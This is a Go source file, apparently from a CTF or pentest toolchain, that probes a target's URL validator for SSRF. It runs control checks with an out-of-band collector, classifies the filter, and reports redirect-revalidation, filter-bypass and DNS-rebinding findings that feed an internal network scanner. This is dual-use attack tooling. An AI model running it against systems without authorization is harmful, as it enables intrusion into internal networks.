package main

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"
)

func controleC0(ctx context.Context, c *corrida, col *coletorHits, coletor destino) error {
	nonce := novoNonce()
	u := strings.TrimRight(c.o.oob, "/") + "/s/" + nonce
	t0 := time.Now()
	cli := &http.Client{Timeout: 5 * time.Second}
	req, err := http.NewRequestWithContext(ctx, "GET", u, nil)
	if err != nil {
		return fmt.Errorf("C0: URL de coletor inválida: %v", err)
	}
	resp, err := cli.Do(req)
	if err == nil {
		io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
		resp.Body.Close()
	}
	h := col.esperarNonce(ctx, nonce, 5*time.Second)
	if h == nil {
		erroExtra := ""
		if err != nil {
			erroExtra = fmt.Sprintf("\n        (a minha própria requisição nem completou: %v)", err)
		}
		return fmt.Errorf(
			"C0 FALHOU: o coletor não registra nem a MINHA própria requisição.\n"+
				"        Busquei %s daqui e nada apareceu em %s em 5 s.%s\n"+
				"        O defeito é do coletor, não do alvo — corrija o -oob-log/-p do oobcatch\n"+
				"        antes de acusar o alvo. Nenhuma requisição foi enviada ao alvo.",
			u, col.fonte.descricao(), erroExtra)
	}
	c.C0ok = true
	c.C0ms = int(time.Since(t0).Milliseconds())
	emit("urlcand", evt{"fam": "controle", "url": u, "nonce": nonce, "ponto": "auto",
		"aceito": true, "status": 200, "ms": c.C0ms, "controle": "c0"})
	pf("C0 ok   : o coletor registrou a minha própria requisição em %d ms (%s de %s)\n",
		c.C0ms, h.Hop, h.SrcIP)
	return nil
}

func controleC1(ctx context.Context, c *corrida, env *enviador, dest destino) error {
	monta := func() Candidato {
		n := novoNonce()
		u := dest.Raw
		if strings.Contains(u, "?") {
			u += "&" + n
		} else {
			u += "?" + n
		}
		return Candidato{Fam: "literal", Papel: "interno", URL: u, Nonce: n,
			Ponto: c.ponto, Controle: "c1"}
	}
	r1 := env.cadastrar(ctx, monta())
	emitirCand(r1, "c1")
	r2 := env.cadastrar(ctx, monta())
	emitirCand(r2, "c1r")
	c.C1, c.C1rep = r1, r2
	c.Res = append(c.Res, r1, r2)

	if r1.Erro != "" && r2.Erro != "" {
		return fmt.Errorf("C1 FALHOU: as duas repetições do cadastro literal deram erro de transporte (%s).\n"+
			"        Sem resposta do alvo não há oráculo nenhum e nada mais faz sentido medir.", r1.Erro)
	}
	if r1.Aceito != r2.Aceito {
		c.Classe = "indeterminado"
		emit("filtroclass", evt{"classe": "indeterminado",
			"evidencia": []string{linhaEvidencia(r1), linhaEvidencia(r2)}})
		return fmt.Errorf(
			"DECISÃO NÃO DETERMINÍSTICA: o mesmo cadastro literal deu %d e %d nas duas repetições.\n"+
				"        %s\n        %s\n"+
				"        Sem oráculo estável não há medição: toda a matriz de mutação mediria o acaso.\n"+
				"        Investigue balanceador com validadores diferentes, cache ou rate limit antes de repetir.",
			r1.Status, r2.Status, linhaEvidencia(r1), linhaEvidencia(r2))
	}
	c.Evidencia = append(c.Evidencia, "C1 literal: "+linhaEvidencia(r1))

	if r1.Aceito {
		c.SemFiltro = true
		c.Classe = "ausente"
		cmds := []string{linhaSSRFScan(env.base, c.ponto,
			fmt.Sprintf("%s://%s:PORT%s", dest.Scheme, dest.Host, caminhoLimpo(dest)))}
		c.achado("ssrf-sem-filtro", "high",
			"o destino interno LITERAL foi aceito: não existe validador de URL",
			fmt.Sprintf("%s\nNão há bypass a demonstrar — o achado é a AUSÊNCIA de controle, e a varredura\n"+
				"de mutações foi abortada porque as 40 linhas seriam todas a mesma coisa.\n"+
				"Repetido duas vezes com o mesmo resultado (%d e %d).",
				linhaEvidencia(r1), r1.Status, r2.Status),
			r1.Cand.URL, dest.Host, cmds)
		emit("filtroclass", evt{"classe": "ausente",
			"evidencia": []string{linhaEvidencia(r1), linhaEvidencia(r2)}, "familias_uteis": []string{}})
		if u, ok := c.candidatoParaMotor(env.base, r1); ok {
			c.achado("ssrf-candidate", "info",
				"SSRF sem filtro: entrada pronta para o ssrfscan varrer a rede interna",
				"", u, dest.Host, nil)
		}
		return nil
	}
	pf("C1 ok   : o literal interno foi RECUSADO (%d) — existe filtro, e há bypass a procurar\n", r1.Status)
	return nil
}

func caminhoLimpo(d destino) string {
	p := d.Path
	if i := strings.IndexAny(p, "?#"); i >= 0 {
		p = p[:i]
	}
	if p == "" {
		p = "/"
	}
	return p
}

func controleC2(ctx context.Context, c *corrida, env *enviador, col *coletorHits, coletor destino) error {
	tentar := func(forma, u string) Resultado {
		n := reNonce.FindString(u)
		cd := Candidato{Fam: "controle", Nota: forma, Papel: "coletor", URL: u, Nonce: n,
			Ponto: c.ponto, Controle: "c2"}
		r := env.cadastrar(ctx, cd)
		emitirCand(r, "c2")
		c.Res = append(c.Res, r)
		return r
	}
	nonce := novoNonce()
	base := strings.TrimRight(c.o.oob, "/")
	r := tentar("direta", base+"/c/"+nonce)
	c.C2, c.C2forma = r, "direta"

	if !r.Aceito && c.o.permitido != "" {
		n2 := novoNonce()
		r2 := tentar("sufixo", coletor.Scheme+"://"+coletor.hostPorta()+"/"+n2+"/."+c.o.permitido)
		if r2.Aceito {
			c.C2, c.C2forma, nonce = r2, "sufixo", n2
			c.C2sufixo = true
			r = r2
		}
	}
	c.Evidencia = append(c.Evidencia, "C2 público ("+c.C2forma+"): "+linhaEvidencia(c.C2))

	if !r.Aceito {
		c.Classe = "allowlist"
		emit("filtroclass", evt{"classe": "allowlist", "evidencia": c.Evidencia})
		msg := fmt.Sprintf(
			"SEM CANAL DE ENTREGA: o validador recusou também o meu coletor público.\n"+
				"        %s\n"+
				"        C1 recusou o interno e C2 recusou o externo: o oráculo não distingue NADA,\n"+
				"        e nenhum candidato desta corrida poderia produzir hit — logo, nenhum\n"+
				"        resultado negativo significaria alguma coisa.\n"+
				"        Caminhos: -permitido <host que o validador aceita> (abre as famílias\n"+
				"        sufixo/userinfo/encode, que são as que furam allowlist), ou -so-aceitacao\n"+
				"        para rodar medindo SÓ aceitação, sem prova de entrega.",
			linhaEvidencia(c.C2))
		if !c.o.soAceita {
			return fmt.Errorf("%s", msg)
		}
		pf("\n%s\n\n", msg)
		c.achado("ssrf-entrega-nao-comprovada", "info",
			"corrida sem canal de entrega: só aceitação foi medida",
			"O validador recusou o coletor público, então nenhum hit era possível. "+
				"Os resultados desta execução medem o VALIDADOR, não o fetcher — e um "+
				"\"aceito\" aqui não prova que a requisição interna foi emitida.",
			c.C2.Cand.URL, "", nil)
		return nil
	}

	pf("C2 ...  : controle benigno aceito (%d) — aguardando o hit por %s\n", r.Status, c.o.espera)
	if c.o.gatilho != "" {
		env.dispararGatilho(ctx, nonce)
	}
	h := col.esperarNonce(ctx, nonce, c.o.espera)
	if h == nil {
		c.achado("ssrf-entrega-nao-comprovada", "info",
			"o alvo aceitou uma URL do usuário e nada chegou ao coletor",
			fmt.Sprintf("controle benigno %s aceito (%d, id=%s) e nenhum hit em %s. "+
				"Esta execução NÃO testou o filtro: nenhum \"sem hit\" dela significa alguma coisa.",
				c.C2.Cand.URL, c.C2.Status, ouTraco(c.C2.RID), c.o.espera),
			c.C2.Cand.URL, "", nil)
		msg := fmt.Sprintf(
			"ENTREGA NÃO COMPROVADA: o controle benigno %s\n"+
				"        foi ACEITO (%d%s) e nenhum hit chegou em %s.\n"+
				"        O coletor está vivo (C0 registrou minha própria requisição em %d ms),\n"+
				"        então o silêncio é do alvo, não meu.\n"+
				"        A corrida NÃO aconteceu: nenhum \"sem hit\" desta execução significa nada.\n"+
				"        Causas, em ordem de frequência:\n"+
				"          - entregador dirigido por evento  → -gatilho '<a requisição que gera o evento>'\n"+
				"          - recurso criado e não ATIVADO    → o cadastro e o enable são chamadas diferentes\n"+
				"          - entrega em lote                 → -drain 3600 e volte depois; os hits tardios\n"+
				"                                              continuam sendo correlacionados ao nonce\n"+
				"          - sem egress do fetcher           → -cego, oráculo de tempo com -pares",
			c.C2.Cand.URL, c.C2.Status, idSufixo(c.C2.RID), c.o.espera, c.C0ms)
		if !c.o.soAceita {
			return fmt.Errorf("%s", msg)
		}
		pf("\n%s\n\n", msg)
		return nil
	}
	c.C2hit = h
	atraso := int(h.T.Sub(c.C2.Enviado).Milliseconds())
	if atraso < 0 {
		atraso = 0
	}
	pf("C2 ok   : o hit chegou de %s (%s) em %d ms — existe fetcher na rede do alvo\n",
		h.SrcIP, h.UA, atraso)
	c.achado("ssrf-egress-confirmado", "med",
		"existe um fetcher, na rede do alvo, buscando URL escolhida pelo usuário",
		fmt.Sprintf("src_ip=%s ua=%q atraso_ms=%d forma=%s\nrequisição que chegou: %s\n"+
			"Isto ainda NÃO é bypass: a URL do controle é pública e legítima. É a prova de que\n"+
			"o canal existe — sem ela, todo \"aceito sem hit\" seria ambíguo.",
			h.SrcIP, h.UA, atraso, c.C2forma, h.Linha),
		c.C2.Cand.URL, h.SrcIP, nil)
	return nil
}

func ouTraco(s string) string {
	if s == "" {
		return "—"
	}
	return s
}

func idSufixo(s string) string {
	if s == "" {
		return ""
	}
	return ", id=" + s
}

func controleC3(ctx context.Context, c *corrida, env *enviador, coletor destino) error {
	manda := func(marca, u string) Resultado {
		n := reNonce.FindString(u)
		cd := Candidato{Fam: "controle", Nota: marca, Papel: "interno", URL: u, Nonce: n,
			Ponto: c.ponto, Controle: marca}
		r := env.cadastrar(ctx, cd)
		emitirCand(r, marca)
		c.Res = append(c.Res, r)
		return r
	}
	nInv := novoNonce()
	c.C3inv = manda("c3-invalid", "http://"+nInv+".invalid/")
	c.Evidencia = append(c.Evidencia, "C3 invalid: "+linhaEvidencia(c.C3inv))

	nNip := novoNonce()
	nipHost := "127-0-0-1." + c.o.dnsSufixo
	c.C3nip = manda("c3-nip", "http://"+nipHost+"/"+nNip)
	c.Evidencia = append(c.Evidencia, "C3 nip: "+linhaEvidencia(c.C3nip))

	c.Classe = classificar(c.C3inv.Aceito, c.C2.Aceito && !c.C2sufixo, c.C3nip.Aceito)
	pf("C3 ok   : classe do filtro = %s\n", c.Classe)
	return nil
}

func (c *corrida) avaliar(base *Req, env *enviador, col *coletorHits) {
	if c.jaEmitido == nil {
		c.jaEmitido = map[string]bool{}
	}
	for _, r := range c.Res {
		if r.Cand.Fam != "redirect" || !r.Aceito {
			continue
		}
		var h1, h2 *Hit
		for i, h := range c.hitsDe(r.Cand.Nonce) {
			switch h.Hop {
			case "h1":
				h1 = &c.Hits[r.Cand.Nonce][i]
			case "h2":
				h2 = &c.Hits[r.Cand.Nonce][i]
			}
		}
		if h2 == nil {
			if h1 != nil && !c.jaEmitido["h1:"+r.Cand.Nonce] {
				c.jaEmitido["h1:"+r.Cand.Nonce] = true
				pf("\nredirect: chegou /h1/%s mas NÃO /h2 — o entregador busca, e não segue o Location.\n"+
					"          Isso é o C2 de novo, e não diz nada sobre revalidação de redirect.\n", r.Cand.Nonce)
			}
			continue
		}
		if c.jaEmitido["redir:"+r.Cand.Nonce] {
			continue
		}
		c.jaEmitido["redir:"+r.Cand.Nonce] = true
		cmds := []string{linhaSSRFScan(base, c.ponto, c.o.redirBase+"/h1/<novo-nonce>")}
		c.achado("ssrf-redirect-nao-revalidado", "high",
			"o entregador segue Location sem revalidar o destino",
			fmt.Sprintf("cadastrado: %s\nchegou /h1/%s de %s (%s)\nchegou /h2/%s de %s — e /h2 NUNCA "+
				"apareceu em requisição alguma que o alvo tenha validado.\n"+
				"Logo, o entregador seguiu um Location: que não passou pelo validador. O próximo\n"+
				"salto da cadeia aponta para %s.\n"+
				"O que isto NÃO prova: que a requisição interna teve SUCESSO — prova que ela foi EMITIDA.",
				r.Cand.URL, r.Cand.Nonce, hitIP(h1), hitUA(h1), r.Cand.Nonce, hitIP(h2), c.o.alvo),
			r.Cand.URL, "redirect", cmds)
		c.emitirParaMotor(base, Resultado{Cand: Candidato{URL: c.ger.dest.Raw}}, "redirect")
	}

	for _, fam := range famOrdem {
		if fam == "redirect" || fam == "rebind" {
			continue
		}
		interno := c.resultadoDe(fam, "interno")
		if interno == nil {
			continue
		}
		var hit *Hit
		for i := range c.Res {
			r := &c.Res[i]
			if r.Cand.Fam != fam || r.Cand.Papel != "coletor" || !r.Aceito {
				continue
			}
			if hs := c.hitsDe(r.Cand.Nonce); len(hs) > 0 {
				hit = &hs[0]
				break
			}
		}
		if hs := c.hitsDe(interno.Cand.Nonce); len(hs) > 0 {
			hit = &hs[0]
		}
		chave := "fam:" + fam
		if hit != nil {
			chave = "famhit:" + fam
		}
		if c.jaEmitido[chave] || (hit == nil && c.jaEmitido["famhit:"+fam]) {
			continue
		}
		c.jaEmitido[chave] = true
		sev := "med"
		prova := "SEM hit correlacionado: está provado que o VALIDADOR aceita esta escrita, e não\n" +
			"que o cliente a disca. Falta a metade da entrega — veja aceitos_sem_hit no end."
		if hit != nil {
			sev = "high"
			prova = fmt.Sprintf("HIT correlacionado: %s de %s (%s) — o mesmo formato de escrita, apontado\n"+
				"ao meu coletor, foi REALMENTE buscado pelo fetcher do alvo. O validador aceita a escrita\n"+
				"e o cliente sabe discá-la: as duas metades.", hit.Linha, hit.SrcIP, hit.UA)
		}
		c.achado("ssrf-filtro-furado", sev,
			fmt.Sprintf("família %s: escrita aceita onde o literal equivalente foi recusado", fam),
			fmt.Sprintf("aceita  : %s\nrecusada: %s\n%s\n(%s)",
				linhaEvidencia(*interno), linhaEvidencia(c.C1), prova, famDesc[fam]),
			interno.Cand.URL, fam,
			[]string{linhaSSRFScan(base, c.ponto, comPORT(interno.Cand.URL, c.ger.dest))})
		c.emitirParaMotor(base, *interno, fam)
	}

	for _, r := range c.Res {
		if r.Cand.Fam != "rebind" || !r.Aceito {
			continue
		}
		hs := c.hitsDe(r.Cand.Nonce)
		if len(hs) == 0 || c.jaEmitido["rebind:"+r.Cand.Nonce] {
			continue
		}
		c.jaEmitido["rebind:"+r.Cand.Nonce] = true
		c.achado("ssrf-rebind-aceito", "high",
			"nome com TTL 0 aceito pelo validador e resolvido de novo na entrega (TOCTOU)",
			fmt.Sprintf("cadastrado: %s\nprimeira resolução: o meu coletor (hit %s de %s)\n"+
				"A segunda resolução é feita pelo cliente HTTP no momento do USO, depois de o\n"+
				"validador já ter decidido — é a janela entre a VALIDAÇÃO e o USO, literal.",
				r.Cand.URL, hs[0].Linha, hs[0].SrcIP),
			r.Cand.URL, "rebind", nil)
	}
}

func (c *corrida) avaliarTardios(base *Req, env *enviador, col *coletorHits) {
	c.avaliar(base, env, col)
}

func hitIP(h *Hit) string {
	if h == nil {
		return "—"
	}
	return h.SrcIP
}

func hitUA(h *Hit) string {
	if h == nil || h.UA == "" {
		return "sem User-Agent"
	}
	return h.UA
}

func comPORT(u string, dest destino) string {
	d, err := parseDestino(u)
	if err != nil || d.Host == "" {
		return u
	}
	caminho := reNonce.ReplaceAllString(d.Path, "x")
	caminho = strings.TrimSuffix(caminho, "?x")
	caminho = strings.TrimSuffix(caminho, "&x")
	if caminho == "" {
		caminho = caminhoLimpo(dest)
	}
	return d.Scheme + "://" + d.Host + ":PORT" + caminho
}

func (c *corrida) emitirParaMotor(base *Req, vencedor Resultado, fam string) {
	if c.jaEmitido["motor"] {
		return
	}
	if fam == "redirect" {
		if !c.jaEmitido["motor-redirect"] {
			c.jaEmitido["motor-redirect"] = true
			emit("log", evt{"lvl": "warn", "msg": "ssrf-candidate NÃO emitido pelo achado de redirect: " +
				"a cadeia 302 gasta um nonce por candidato e o ssrfscan precisa trocar PORT a cada " +
				"requisição. O achado de redirect vale por si; o fato para o motor sai se alguma " +
				"família de mutação também furar."})
			pf("\nnota: o achado de redirect não vira fato ssrf-candidate — o ssrfscan troca PORT a\n" +
				"      cada requisição e a cadeia 302 tem um nonce por candidato. Se nenhuma família\n" +
				"      de mutação furar, a varredura interna é manual.\n")
		}
		return
	}
	u, ok := c.candidatoParaMotor(base, vencedor)
	if !ok {
		if !c.jaEmitido["motor-aviso"] {
			c.jaEmitido["motor-aviso"] = true
			emit("log", evt{"lvl": "warn", "msg": "ssrf-candidate NÃO emitido: a ruleSSRFScan do ctfmotor " +
				"só repassa -u, e este cadastro é " + base.Method + " com ponto " + c.ponto +
				". A linha completa (com -X/-d) está no cmds do achado."})
			pf("\nnota: o fato ssrf-candidate para o motor não foi emitido — a regra ruleSSRFScan\n" +
				"      só repassa -u, e este cadastro não é GET com a URL na query. A linha\n" +
				"      completa do ssrfscan está no cmds do achado acima.\n")
		}
		return
	}
	c.jaEmitido["motor"] = true
	c.achado("ssrf-candidate", "info",
		"SSRF confirmada ("+fam+"): entrada pronta para o ssrfscan varrer a rede interna",
		"", u, c.ger.dest.Host, nil)
}
